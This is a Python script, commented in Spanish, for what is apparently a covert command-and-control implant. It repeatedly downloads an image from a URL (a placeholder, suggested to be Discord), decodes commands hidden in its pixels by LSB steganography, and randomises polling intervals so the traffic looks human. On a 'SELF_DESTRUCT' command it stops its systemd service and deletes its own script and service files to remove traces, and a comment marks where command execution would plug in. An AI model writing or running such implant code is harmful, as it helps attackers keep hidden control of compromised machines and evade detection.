import requests
from PIL import Image
from io import BytesIO
import random
import time
import subprocess
import os

def extract_text_from_image(image):
    """
    Extrae el string de texto oculto en una imagen usando esteganografía LSB.
    Modificada para tomar un objeto PIL Image en lugar de path.
    """
    if image.mode != 'RGB':
        image = image.convert('RGB')
    
    # Obtener los píxeles
    pixels = list(image.getdata())
    
    # Extraer los LSB
    bin_text = ''
    for pixel in pixels:
        r, g, b = pixel
        bin_text += str(r & 1)
        bin_text += str(g & 1)
        bin_text += str(b & 1)
    
    # Convertir de binario a texto hasta el delimitador
    text = ''
    for i in range(0, len(bin_text), 8):
        byte = bin_text[i:i+8]
        if byte == '00000000':
            break
        text += chr(int(byte, 2))
    
    return text

def get_jitter(base_delay):
    """
    Añade jitter aleatorio para simular tráfico humano.
    """
    return base_delay + random.uniform(-0.5, 0.5) * base_delay

def self_destruct():
    """
    Auto-destrucción: detiene el servicio, borra archivos y se cierra.
    """
    try:
        # Detener el servicio systemd
        subprocess.run(['sudo', 'systemctl', 'stop', 'script.service'], check=True)
        subprocess.run(['sudo', 'systemctl', 'disable', 'script.service'], check=True)
        
        # Borrar archivos
        script_path = '/home/user/scripts/main.py'  # Ajusta según tu path
        service_path = '/etc/systemd/system/script.service'
        if os.path.exists(script_path):
            os.remove(script_path)
        if os.path.exists(service_path):
            os.remove(service_path)
        
        print("Auto-destrucción completada.")
        exit(0)
    except Exception as e:
        print(f"Error en auto-destrucción: {e}")

def download_and_extract(url, base_delay=10):
    """
    Descarga una imagen desde una URL en memoria y extrae texto oculto.
    Funciona en segundo plano con jitter.
    """
    while True:
        try:
            response = requests.get(url)
            if response.status_code == 200:
                # Cargar imagen en memoria
                image = Image.open(BytesIO(response.content))
                # Extraer texto
                extracted_text = extract_text_from_image(image)
                if extracted_text:
                    print(f"Texto extraído: {extracted_text}")
                    if extracted_text.strip() == 'SELF_DESTRUCT':
                        self_destruct()
                    # Aquí puedes integrar execute_command si es un comando
                else:
                    print("No se encontró texto oculto.")
            else:
                print(f"Error al descargar imagen: {response.status_code}")
        except Exception as e:
            print(f"Error: {e}")
        
        # Esperar con jitter
        delay = get_jitter(base_delay)
        print(f"Esperando {delay:.2f} segundos...")
        time.sleep(delay)

if __name__ == "__main__":
    # Ejemplo de uso
    # Reemplaza con la URL de la imagen en Discord o enlace directo
    IMAGE_URL = "https://example.com/image.png"  # Placeholder
    BASE_DELAY = 10  # Segundos base entre consultas
    
    download_and_extract(IMAGE_URL, BASE_DELAY)